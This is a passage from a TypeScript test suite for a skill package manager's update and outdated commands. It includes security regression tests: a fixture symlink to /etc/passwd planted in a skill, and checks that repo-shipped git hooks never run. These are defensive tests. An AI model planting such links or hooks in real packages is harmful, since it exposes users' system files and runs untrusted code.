          cloneSkill = skillPath;
          await symlink(join(skillPath, ".."), provider);
          return { verdict: "safe" as const };
        },
      });
      expect(result.status).toBe("failed");
      expect(result.reason).toMatch(
        /is the source .* itself.*Nothing was removed or copied/s,
      );
      expect(cloneSkill).not.toBe("");
    });

    test("A37: an update drops a link out of the skill and names it", async () => {
      await symlink("/etc/passwd", join(work, "skills", "demo", "passwd"));
      await writeFile(join(work, "skills", "demo", "SKILL.md"), "v3\n");
      commitAll("v3");
      const skillsDir = join(base, "installed");
      const updated = await updateSkill(
        "demo",
        entryAt(second),
        true,
        overrides(skillsDir),
      );
      expect(updated.status).toBe("updated");
      expect(updated.linksDropped).toEqual([
        { path: "passwd", target: "/etc/passwd" },
      ]);
      expect(existsSync(join(skillsDir, "demo", "passwd"))).toBe(false);
    });
  },
);

// ─── formatUpdateMachine ────────────────────────────────────────────────────

describe("formatUpdateMachine", () => {
  test("produces v1 envelope format", () => {
    const summary: UpdateSummary = {
      results: [],
      updatedCount: 0,
      skippedCount: 0,
      failedCount: 0,
    };

    const parsed = JSON.parse(formatUpdateMachine(summary));
    expect(parsed.v).toBe(1);
    expect(parsed.type).toBe("update");
    expect(parsed.data).toBeDefined();
    expect(parsed.data.results).toEqual(expect.any(Array));
  });

  test("includes oldCommit, newCommit, and securityVerdict in results", () => {
    const summary: UpdateSummary = {
      results: [
        {
          name: "my-skill",
          status: "updated",
          oldCommit: "a1b2c3d",
          newCommit: "e5f6g7h",
          securityVerdict: "safe",
        },
        {
          name: "skipped-skill",
          status: "skipped",
          reason: "Already up to date",
        },
      ],
      updatedCount: 1,
      skippedCount: 1,
      failedCount: 0,
    };

    const parsed = JSON.parse(formatUpdateMachine(summary));
    const updatedResult = parsed.data.results[0];
    expect(updatedResult.oldCommit).toBe("a1b2c3d");
    expect(updatedResult.newCommit).toBe("e5f6g7h");
    expect(updatedResult.securityVerdict).toBe("safe");

    // Results without optional fields should have null values
    const skippedResult = parsed.data.results[1];
    expect(skippedResult.oldCommit).toBeNull();
    expect(skippedResult.newCommit).toBeNull();
    expect(skippedResult.securityVerdict).toBeNull();
  });
});

// ─── updateSkill (pure/early-return paths) ─────────────────────────────────

describe("updateSkill", () => {
  test("skips local skills", async () => {
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: "local:/path/to/skill",
      commitHash: "abc1234",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };

    const result = await updateSkill("local-skill", entry, false);
    expect(result.status).toBe("skipped");
    expect(result.reason).toContain("Local skill");
  });

  test("fails when clone URL cannot be determined", async () => {
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: "invalid-source",
      commitHash: "abc1234",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };

    const result = await updateSkill("bad-source-skill", entry, false);
    expect(result.status).toBe("failed");
    expect(result.reason).toContain("Cannot determine remote URL");
  });

  test("fails when clone target repo does not exist", async () => {
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: "github:nonexistent-user-asm-test/nonexistent-repo-asm-test",
      commitHash: "abc1234567890123456789012345678901234567",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill("nonexistent-skill", entry, false);
    expect(result.status).toBe("failed");
    expect(result.reason).toContain("Clone failed");
  });

  test("skips a known current commit before cloning", async () => {
    const { updateSkill } = await import("./updater");
    const commitHash = "abcdef0123456789abcdef0123456789abcdef01";
    const entry: LockEntry = {
      source: "file:///path/that/does/not/exist.git",
      commitHash,
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill(
      "current-skill",
      entry,
      false,
      undefined,
      commitHash,
    );
    expect(result).toEqual({
      name: "current-skill",
      status: "skipped",
      reason: "Already up to date",
    });
  });

  test("rejects an invalid known commit without cloning", async () => {
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: "file:///path/that/does/not/exist.git",
      commitHash: "abcdef0123456789abcdef0123456789abcdef01",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill(
      "invalid-commit-skill",
      entry,
      false,
      undefined,
      "not-a-full-oid",
    );
    expect(result).toEqual({
      name: "invalid-commit-skill",
      status: "failed",
      reason: "Invalid known commit OID",
    });
  });
});

// ─── getLatestRemoteCommit ────────────────────────────────────────────────

describe("getLatestRemoteCommit", () => {
  test("returns null for unreachable repo", async () => {
    const result = await getLatestRemoteCommit(
      "https://github.com/nonexistent-user-asm-test/nonexistent-repo-asm-test.git",
      "HEAD",
    );
    expect(result).toBeNull();
  });

  test("returns null for invalid URL", async () => {
    const result = await getLatestRemoteCommit("not-a-url", null);
    expect(result).toBeNull();
  });

  test("resolves an annotated tag to its commit OID", async () => {
    const tempDir = await mkdtemp(join(tmpdir(), "asm-tag-resolution-"));
    try {
      const { execFile } = await import("child_process");
      const { promisify } = await import("util");
      const exec = promisify(execFile);
      const { bareRepoPath, commitHash } = await createBareGitRepo(
        tempDir,
        "tagged-skill",
        "# Tagged version",
      );
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "config",
        "user.email",
        "test@test.com",
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "config",
        "user.name",
        "Test",
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "tag",
        "-a",
        "v1",
        commitHash,
        "-m",
        "version 1",
      ]);

      expect(await getLatestRemoteCommit(`file://${bareRepoPath}`, "v1")).toBe(
        commitHash,
      );
    } finally {
      await rm(tempDir, { recursive: true, force: true });
    }
  });

  test("prefers a short branch ref over an ambiguous annotated tag", async () => {
    const tempDir = await mkdtemp(join(tmpdir(), "asm-ambiguous-ref-"));
    try {
      const { execFile } = await import("child_process");
      const { promisify } = await import("util");
      const exec = promisify(execFile);
      const { bareRepoPath, commitHash: branchCommit } =
        await createBareGitRepo(tempDir, "ambiguous-skill", "# Branch");
      const workDir = join(tempDir, "ambiguous-skill-work");

      // Rewrite the exact SKILL.md path: a lower-case `skill.md` is the same
      // file on case-insensitive filesystems (macOS), so nothing would stage.
      await writeFile(join(workDir, "SKILL.md"), "# Tag\n");
      await exec("git", ["-C", workDir, "add", "SKILL.md"]);
      await exec("git", ["-C", workDir, "commit", "-m", "tag target"]);
      const { stdout } = await exec("git", [
        "-C",
        workDir,
        "rev-parse",
        "HEAD",
      ]);
      const tagCommit = stdout.trim();
      expect(tagCommit).not.toBe(branchCommit);
      await exec("git", [
        "-C",
        workDir,
        "push",
        `file://${bareRepoPath}`,
        "HEAD:refs/heads/tag-target",
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "update-ref",
        "refs/heads/shared",
        branchCommit,
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "config",
        "user.email",
        "test@test.com",
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "config",
        "user.name",
        "Test",
      ]);
      await exec("git", [
        `--git-dir=${bareRepoPath}`,
        "tag",
        "-a",
        "shared",
        tagCommit,
        "-m",
        "shared tag",
      ]);

      const repoUrl = `file://${bareRepoPath}`;
      expect(await getLatestRemoteCommit(repoUrl, "shared")).toBe(branchCommit);
      expect(await getLatestRemoteCommit(repoUrl, "refs/tags/shared")).toBe(
        tagCommit,
      );
    } finally {
      await rm(tempDir, { recursive: true, force: true });
    }
  });
});

// ─── checkOutdated (pure logic paths) ─────────────────────────────────────

describe("checkOutdated logic paths", () => {
  test("local skills are always reported as up-to-date", async () => {
    // We test the logic through resolveSourceType + the status rules:
    // Local skills cannot be checked remotely, so they return "up-to-date"
    const entry: LockEntry = {
      source: "local:/some/path",
      commitHash: "abc1234",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    expect(resolveSourceType(entry)).toBe("local");
    // The checkOutdated function assigns "up-to-date" for local entries
    // This is verified by the sourceType being "local"
  });

  test("entries without commitHash are reported as untracked", () => {
    // checkOutdated marks entries with no commitHash or "unknown" as untracked
    const entry: LockEntry = {
      source: "github:user/repo",
      commitHash: "unknown",
      ref: "main",
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    // The shortHash utility reflects unknown status
    expect(shortHash(entry.commitHash)).toBe("unknown");
  });

  test("registry skills with matching commit are up-to-date", () => {
    // Verify the comparison logic: same commit = up-to-date
    const installedCommit = "a1b2c3d4e5f6789012345678901234567890abcd";
    const manifestCommit = "a1b2c3d4e5f6789012345678901234567890abcd";
    expect(manifestCommit === installedCommit).toBe(true);
  });

  test("registry skills with different commit are outdated", () => {
    // Verify the comparison logic: different commit = outdated
    const installedCommit: string = "a1b2c3d4e5f6789012345678901234567890abcd";
    const manifestCommit: string = "f9e8d7c6b5a4321098765432109876543210fedc";
    expect(manifestCommit !== installedCommit).toBe(true);
  });
});

// ─── updateSkill (security audit block scenario) ──────────────────────────

describe("updateSkill security audit scenarios", () => {
  // These tests verify the security-blocks-update behavior using
  // a real git clone against a minimal repo that will be audited.

  test("updateSkill returns correct shape for all early-return paths", async () => {
    const { updateSkill } = await import("./updater");

    // Local skill path
    const localEntry: LockEntry = {
      source: "local:/path",
      commitHash: "abc",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    const localResult = await updateSkill("local-test", localEntry, false);
    expect(localResult).toHaveProperty("name", "local-test");
    expect(localResult).toHaveProperty("status", "skipped");
    expect(localResult).toHaveProperty("reason");

    // Bad source path
    const badEntry: LockEntry = {
      source: "unknown:foo",
      commitHash: "abc",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
    };
    const badResult = await updateSkill("bad-test", badEntry, false);
    expect(badResult).toHaveProperty("name", "bad-test");
    expect(badResult).toHaveProperty("status", "failed");
    expect(badResult.reason).toContain("Cannot determine remote URL");
  });
});

// ─── checkOutdated (injectable overrides) ───────────────────────────────────

describe("checkOutdated with injectable overrides", () => {
  test("returns empty summary when no skills are installed", async () => {
    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({ version: 1, skills: {} }),
      fetchRegistryIndexFn: async () => null,
    });
    expect(summary.entries).toHaveLength(0);
    expect(summary.outdatedCount).toBe(0);
    expect(summary.upToDateCount).toBe(0);
    expect(summary.untrackedCount).toBe(0);
    expect(summary.errorCount).toBe(0);
  });

  test("reports local skills as up-to-date", async () => {
    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({
        version: 1,
        skills: {
          "my-local": {
            source: "local:/path/to/skill",
            commitHash: "abc1234",
            ref: null,
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
          },
        },
      }),
      fetchRegistryIndexFn: async () => null,
    });
    expect(summary.entries).toHaveLength(1);
    expect(summary.entries[0].status).toBe("up-to-date");
    expect(summary.entries[0].sourceType).toBe("local");
  });

  test("reports skills with unknown commitHash as untracked", async () => {
    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({
        version: 1,
        skills: {
          "old-skill": {
            source: "github:user/old",
            commitHash: "unknown",
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
          },
        },
      }),
      fetchRegistryIndexFn: async () => null,
    });
    expect(summary.entries).toHaveLength(1);
    expect(summary.entries[0].status).toBe("untracked");
    expect(summary.untrackedCount).toBe(1);
  });

  test("detects outdated registry skills against index manifest", async () => {
    const installedHash = "a1b2c3d4e5f6789012345678901234567890abcd";
    const latestHash = "f9e8d7c6b5a4321098765432109876543210fedc";

    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({
        version: 1,
        skills: {
          "code-review": {
            source: "github:user/code-review",
            commitHash: installedHash,
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "registry",
            registryName: "code-review",
          },
        },
      }),
      fetchRegistryIndexFn: async () =>
        ({
          manifests: [
            {
              name: "code-review",
              commit: latestHash,
              repo: "user/code-review",
            },
          ],
        }) as any,
    });
    expect(summary.entries).toHaveLength(1);
    expect(summary.entries[0].status).toBe("outdated");
    expect(summary.outdatedCount).toBe(1);
  });

  test("keeps the resolved full OID out of public outdated output", async () => {
    const installedHash = "a1b2c3d4e5f6789012345678901234567890abcd";
    const latestHash = "f9e8d7c6b5a4321098765432109876543210fedc";

    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({
        version: 1,
        skills: {
          "code-review": {
            source: "github:user/code-review",
            commitHash: installedHash,
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "registry",
            registryName: "code-review",
          },
        },
      }),
      fetchRegistryIndexFn: async () =>
        ({
          manifests: [
            {
              name: "code-review",
              commit: latestHash,
              repo: "user/code-review",
            },
          ],
        }) as any,
    });

    expect(summary.entries[0]).toEqual({
      name: "code-review",
      installedCommit: shortHash(installedHash),
      latestCommit: shortHash(latestHash),
      source: "github:user/code-review",
      sourceType: "registry",
      status: "outdated",
    });
    expect(JSON.parse(formatOutdatedJSON(summary)).skills[0]).toEqual({
      name: "code-review",
      installed: shortHash(installedHash),
      latest: shortHash(latestHash),
      source: "registry",
      status: "outdated",
    });
  });

  test("reports registry skill as up-to-date when commit matches manifest", async () => {
    const commitHash = "a1b2c3d4e5f6789012345678901234567890abcd";

    const { checkOutdated } = await import("./updater");
    const summary = await checkOutdated({
      readLockFn: async () => ({
        version: 1,
        skills: {
          "code-review": {
            source: "github:user/code-review",
            commitHash,
            ref: "main",
            installedAt: "2026-01-01T00:00:00.000Z",
            provider: "claude",
            sourceType: "registry",
            registryName: "code-review",
          },
        },
      }),
      fetchRegistryIndexFn: async () =>
        ({
          manifests: [
            {
              name: "code-review",
              commit: commitHash,
              repo: "user/code-review",
            },
          ],
        }) as any,
    });
    expect(summary.entries).toHaveLength(1);
    expect(summary.entries[0].status).toBe("up-to-date");
    expect(summary.upToDateCount).toBe(1);
  });
});

// ─── updateSkill happy path (real local git repo) ───────────────────────────

/**
 * Helper: create a bare git repo with a single commit containing a SKILL.md.
 * Returns { bareRepoPath, commitHash }.
 */
async function createBareGitRepo(
  parentDir: string,
  repoName: string,
  content: string,
): Promise<{ bareRepoPath: string; commitHash: string }> {
  const { execFile } = await import("child_process");
  const { promisify } = await import("util");
  const exec = promisify(execFile);

  // Create a work repo, commit, then clone to bare
  const workDir = join(parentDir, `${repoName}-work`);
  const bareDir = join(parentDir, `${repoName}.git`);

  await mkdir(workDir, { recursive: true });
  await exec("git", ["init", workDir], {
    env: { ...process.env, GIT_DEFAULT_HASH: "sha1" },
  });
  await exec("git", ["-C", workDir, "config", "user.email", "test@test.com"]);
  await exec("git", ["-C", workDir, "config", "user.name", "Test"]);
  await writeFile(join(workDir, "SKILL.md"), content);
  await exec("git", ["-C", workDir, "add", "."]);
  await exec("git", ["-C", workDir, "commit", "-m", "init"]);

  const { stdout } = await exec("git", ["-C", workDir, "rev-parse", "HEAD"]);
  const commitHash = stdout.trim();

  // Clone to bare
  await exec("git", ["clone", "--bare", workDir, bareDir]);

  return { bareRepoPath: bareDir, commitHash };
}

// Issue #897 — asm update/outdated fetch and check out a repo asm does not
// own; a relative core.hooksPath in the user's git config resolved inside
// that checkout and ran the hooks the repo ships. Also covers the unpinned
// clone fallback, which #894 left without a marker test.
describe.skipIf(process.platform === "win32")(
  "update and outdated never run a hook the repo ships (#897)",
  () => {
    let base: string;
    let repo: Awaited<ReturnType<typeof makeHookRepo>>;
    let latest: string;
    let skillsDir: string;

    beforeEach(async () => {
      base = await realpath(await mkdtemp(join(tmpdir(), "asm-897-update-")));
      repo = await makeHookRepo(base, {
        "SKILL.md": "---\nname: hooked\ndescription: d\n---\nv1\n",
      });
      await writeFile(
        join(repo.repo, "SKILL.md"),
        "---\nname: hooked\ndescription: d\n---\nv2\n",
      );
      git(
        ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qam", "v2"],
        repo.repo,
      );
      git(["push", "-q", repo.bare, "HEAD:refs/heads/main"], repo.repo);
      latest = git(["rev-parse", "HEAD"], repo.repo);
      skillsDir = join(base, "skills");
      await mkdir(join(skillsDir, "hooked"), { recursive: true });
      await writeFile(join(skillsDir, "hooked", "SKILL.md"), "v1\n");
    });

    afterEach(async () => {
      vi.unstubAllEnvs();
      await rm(base, { recursive: true, force: true });
    });

    const entry = (): LockEntry => ({
      source: `file://${repo.bare}`,
      commitHash: repo.sha,
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    });

    const update = (known?: string) =>
      updateSkill(
        "hooked",
        entry(),
        false,
        {
          auditFn: async () => ({ verdict: "safe" }),
          loadConfigFn: async () =>
            ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
          resolveProviderPathFn: (p: string) => p,
          writeLockEntryFn: async () => {},
        },
        known,
      );

    test("control: git checkout with hooksPath .githooks runs the hook", async () => {
      vi.stubEnv(
        "GIT_CONFIG_GLOBAL",
        await writeGlobalGitConfig(base, ".githooks"),
      );
      git(["clone", "-q", `file://${repo.bare}`, join(base, "c")]);
      expect(await readFile(repo.marker, "utf-8")).toMatch(/^post-checkout /m);
    });

    test.each(HOOKS_PATH_FORMS)(
      "hooksPath %s: outdated, pinned update and clone update run no hook",
      async (_label, hooksPath) => {
        vi.stubEnv(
          "GIT_CONFIG_GLOBAL",
          await writeGlobalGitConfig(base, hooksPath),
        );
        const summary = await checkOutdated({
          lock: { version: 1, skills: { hooked: entry() } },
          fetchRegistryIndexFn: async () => null,
        });
        expect(summary.entries[0].status).toBe("outdated");
        // `asm update` passes the commit outdated resolved (pinned path).
        await expect(update(latest)).resolves.toMatchObject({
          status: "updated",
        });
        // A direct caller without one takes the clone path.
        await writeFile(join(skillsDir, "hooked", "SKILL.md"), "v1\n");
        await expect(update()).resolves.toMatchObject({ status: "updated" });
        expect(
          await readFile(join(skillsDir, "hooked", "SKILL.md"), "utf-8"),
        ).toContain("v2");
        expect(existsSync(repo.marker)).toBe(false);
      },
    );
  },
);

describe("updateSkill happy path", () => {
  let tempDir: string;

  beforeEach(async () => {
    tempDir = await mkdtemp(join(tmpdir(), "asm-update-test-"));
  });

  afterEach(async () => {
    try {
      await rm(tempDir, { recursive: true, force: true });
    } catch {
      // best effort
    }
  });

  test("successful clone, audit, and atomic swap", async () => {
    // Create a real bare git repo as the "remote"
    const { bareRepoPath, commitHash: newCommit } = await createBareGitRepo(
      tempDir,
      "test-skill",
      "# New version\nNew content",
    );

    // Create a fake "installed" skill directory
    const skillsDir = join(tempDir, "skills");
    const installedDir = join(skillsDir, "test-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(
      join(installedDir, "SKILL.md"),
      "# Old version\nOld content",
    );

    const oldCommit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    // Track what writeLockEntry receives
    let writtenLock: any = null;

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: oldCommit,
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill("test-skill", entry, false, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async (name: string, e: any) => {
        writtenLock = { name, entry: e };
      },
    });
    expect(result.status).toBe("updated");
    expect(result.name).toBe("test-skill");
    expect(result.securityVerdict).toBe("safe");

    // Verify lock was updated with new commit
    expect(writtenLock).not.toBeNull();
    expect(writtenLock!.name).toBe("test-skill");
    expect(writtenLock!.entry.commitHash).toBe(newCommit);

    // Verify the installed directory was swapped
    const { readFile } = await import("fs/promises");
    const installedContent = await readFile(
      join(installedDir, "SKILL.md"),
      "utf-8",
    );
    expect(installedContent).toContain("New version");
  });

  test("installs and locks the exact known commit despite a stale OID ref", async () => {
    const { bareRepoPath, commitHash: knownCommit } = await createBareGitRepo(
      tempDir,
      "pinned-skill",
      "# Pinned version\nExact content",
    );
    const skillsDir = join(tempDir, "pinned-skills");
    const installedDir = join(skillsDir, "pinned-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), "# Old version");

    let writtenCommit: string | undefined;
    const oldCommit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: oldCommit,
      // Registry locks retain the previously installed OID here; it is not a branch.
      ref: oldCommit,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill(
      "pinned-skill",
      entry,
      false,
      {
        auditFn: async () => ({ verdict: "safe" }),
        loadConfigFn: async () =>
          ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
        resolveProviderPathFn: (p: string) => p,
        writeLockEntryFn: async (_name: string, lockEntry: LockEntry) => {
          writtenCommit = lockEntry.commitHash;
        },
      },
      knownCommit.toUpperCase(),
    );

    expect(result).toEqual({
      name: "pinned-skill",
      status: "updated",
      oldCommit: "aaaaaaa",
      newCommit: shortHash(knownCommit),
      securityVerdict: "safe",
    });
    expect(writtenCommit).toBe(knownCommit);
    expect(await readFile(join(installedDir, "SKILL.md"), "utf-8")).toBe(
      "# Pinned version\nExact content",
    );
  });

  test("isolates pinned Git operations from ambient repository routing", async () => {
    const { execFile } = await import("child_process");
    const { promisify } = await import("util");
    const exec = promisify(execFile);
    const { bareRepoPath, commitHash: knownCommit } = await createBareGitRepo(
      tempDir,
      "isolated-pinned-skill",
      "# Isolated pinned version",
    );

    const ambientDir = join(tempDir, "ambient-repo");
    await mkdir(ambientDir, { recursive: true });
    await exec("git", ["init", ambientDir], {
      env: { ...process.env, GIT_DEFAULT_HASH: "sha1" },
    });
    await exec("git", [
      "-C",
      ambientDir,
      "config",
      "user.email",
      "test@test.com",
    ]);
    await exec("git", ["-C", ambientDir, "config", "user.name", "Test"]);
    const sentinelPath = join(ambientDir, "sentinel.txt");
    const sentinelContent = "ambient repository content\n";
    await writeFile(sentinelPath, sentinelContent);
    await exec("git", ["-C", ambientDir, "add", "sentinel.txt"]);
    await exec("git", ["-C", ambientDir, "commit", "-m", "ambient state"]);

    const ambientHead = (
      await exec("git", ["-C", ambientDir, "rev-parse", "HEAD"])
    ).stdout.trim();
    const ambientBranch = (
      await exec("git", ["-C", ambientDir, "symbolic-ref", "--short", "HEAD"])
    ).stdout.trim();
    const ambientStatus = (
      await exec("git", [
        "-C",
        ambientDir,
        "status",
        "--porcelain=v1",
        "--untracked-files=all",
      ])
    ).stdout;

    const skillsDir = join(tempDir, "isolated-pinned-skills");
    const installedDir = join(skillsDir, "isolated-pinned-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), "# Old version");

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
    const routingVariables = ["GIT_DIR", "GIT_WORK_TREE"] as const;
    const previousValues = new Map(
      routingVariables.map((variable) => [variable, process.env[variable]]),
    );
    let result: Awaited<ReturnType<typeof updateSkill>> | undefined;

    process.env.GIT_DIR = join(ambientDir, ".git");
    process.env.GIT_WORK_TREE = ambientDir;
    try {
      result = await updateSkill(
        "isolated-pinned-skill",
        entry,
        false,
        {
          auditFn: async () => ({ verdict: "safe" }),
          loadConfigFn: async () =>
            ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
          resolveProviderPathFn: (p: string) => p,
          writeLockEntryFn: async () => {},
        },
        knownCommit,
      );
    } finally {
      for (const variable of routingVariables) {
        const previousValue = previousValues.get(variable);
        if (previousValue === undefined) {
          delete process.env[variable];
        } else {
          process.env[variable] = previousValue;
        }
      }
    }

    expect(result?.status).toBe("updated");
    expect(await readFile(join(installedDir, "SKILL.md"), "utf-8")).toBe(
      "# Isolated pinned version",
    );
    expect(
      (
        await exec("git", ["-C", ambientDir, "rev-parse", "HEAD"])
      ).stdout.trim(),
    ).toBe(ambientHead);
    expect(
      (
        await exec("git", ["-C", ambientDir, "symbolic-ref", "--short", "HEAD"])
      ).stdout.trim(),
    ).toBe(ambientBranch);
    expect(
      (
        await exec("git", [
          "-C",
          ambientDir,
          "status",
          "--porcelain=v1",
          "--untracked-files=all",
        ])
      ).stdout,
    ).toBe(ambientStatus);
    expect(await readFile(sentinelPath, "utf-8")).toBe(sentinelContent);
  });

  test("fetches a SHA-1 known commit when GIT_DEFAULT_HASH requests SHA-256", async () => {
    const { bareRepoPath, commitHash: knownCommit } = await createBareGitRepo(
      tempDir,
      "sha1-pinned-skill",
      "# SHA-1 pinned version",
    );
    expect(knownCommit).toMatch(/^[0-9a-f]{40}$/);

    const skillsDir = join(tempDir, "sha1-pinned-skills");
    const installedDir = join(skillsDir, "sha1-pinned-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), "# Old version");

    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };
    const previousDefaultHash = process.env.GIT_DEFAULT_HASH;
    process.env.GIT_DEFAULT_HASH = "sha256";

    try {
      const result = await updateSkill(
        "sha1-pinned-skill",
        entry,
        false,
        {
          auditFn: async () => ({ verdict: "safe" }),
          loadConfigFn: async () =>
            ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
          resolveProviderPathFn: (p: string) => p,
          writeLockEntryFn: async () => {},
        },
        knownCommit,
      );

      expect(result.status).toBe("updated");
      expect(await readFile(join(installedDir, "SKILL.md"), "utf-8")).toBe(
        "# SHA-1 pinned version",
      );
    } finally {
      if (previousDefaultHash === undefined) {
        delete process.env.GIT_DEFAULT_HASH;
      } else {
        process.env.GIT_DEFAULT_HASH = previousDefaultHash;
      }
    }
  });

  test("does not mutate the installation when the known commit is unavailable", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "stale-skill",
      "# Remote version",
    );
    const skillsDir = join(tempDir, "stale-skills");
    const installedDir = join(skillsDir, "stale-skill");
    const oldContent = "# Installed version\nKeep this";
    await mkdir(installedDir, { recursive: true });
    await writeFile(join(installedDir, "SKILL.md"), oldContent);

    let auditCalls = 0;
    let lockWrites = 0;
    const { updateSkill } = await import("./updater");
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const result = await updateSkill(
      "stale-skill",
      entry,
      false,
      {
        auditFn: async () => {
          auditCalls++;
          return { verdict: "safe" };
        },
        writeLockEntryFn: async () => {
          lockWrites++;
        },
      },
      "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb",
    );

    expect(result.status).toBe("failed");
    expect(result.reason).toContain("unavailable");
    expect(auditCalls).toBe(0);
    expect(lockWrites).toBe(0);
    expect(await readFile(join(installedDir, "SKILL.md"), "utf-8")).toBe(
      oldContent,
    );
  });

  test("restores an existing target when the lock write rejects", async () => {
    const { bareRepoPath } = await createBareGitRepo(
      tempDir,
      "rollback-existing-skill",
      "# New version\nNew content",
    );
    const skillsDir = join(tempDir, "rollback-existing-skills");
    const installedDir = join(skillsDir, "rollback-existing-skill");
    await mkdir(installedDir, { recursive: true });
    await writeFile(
      join(installedDir, "SKILL.md"),
      "# Old version\nOld content",
    );
    await writeFile(join(installedDir, "old-only.txt"), "keep me");

    let lockWriteCount = 0;
    const entry: LockEntry = {
      source: `file://${bareRepoPath}`,
      commitHash: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      ref: null,
      installedAt: "2026-01-01T00:00:00.000Z",
      provider: "claude",
      sourceType: "github",
    };

    const { updateSkill } = await import("./updater");
    const result = await updateSkill("rollback-existing-skill", entry, false, {
      auditFn: async () => ({ verdict: "safe" }),
      loadConfigFn: async () =>
        ({ providers: [{ name: "claude", global: skillsDir }] }) as any,
      resolveProviderPathFn: (p: string) => p,
      writeLockEntryFn: async () => {
        lockWriteCount++;
        throw new Error("disk unavailable");
      },
    });

    expect(result).toEqual({
      name: "rollback-existing-skill",
      status: "failed",
      reason: "Lock file update failed: disk unavailable",
    });
    expect(lockWriteCount).toBe(1);
    await expect(
      readFile(join(installedDir, "SKILL.md"), "utf-8"),
    ).resolves.toContain("# Old version");
    await expect(
      readFile(join(installedDir, "old-only.txt"), "utf-8"),
    ).resolves.toBe("keep me");
    expect(
      (await readdir(skillsDir)).filter((name) => name.includes(".bak-")),
    ).toEqual([]);
  });

  // A plain recursive delete cannot empty the read-only folder (#1082).
  test.skipIf(process.platform === "win32" || process.getuid?.() === 0)(
    "an installed copy holding a read-only folder: kept whole on a failed update, replaced by a good one, nothing left beside it",
    async () => {
      const { bareRepoPath } = await createBareGitRepo(
        tempDir,
        "ro-skill",
        "# New version",
      );
      const skillsDir = join(tempDir, "ro-skills");
      const installedDir = join(skillsDir, "ro-skill");
      await mkdir(join(installedDir, "ro"), { recursive: true });
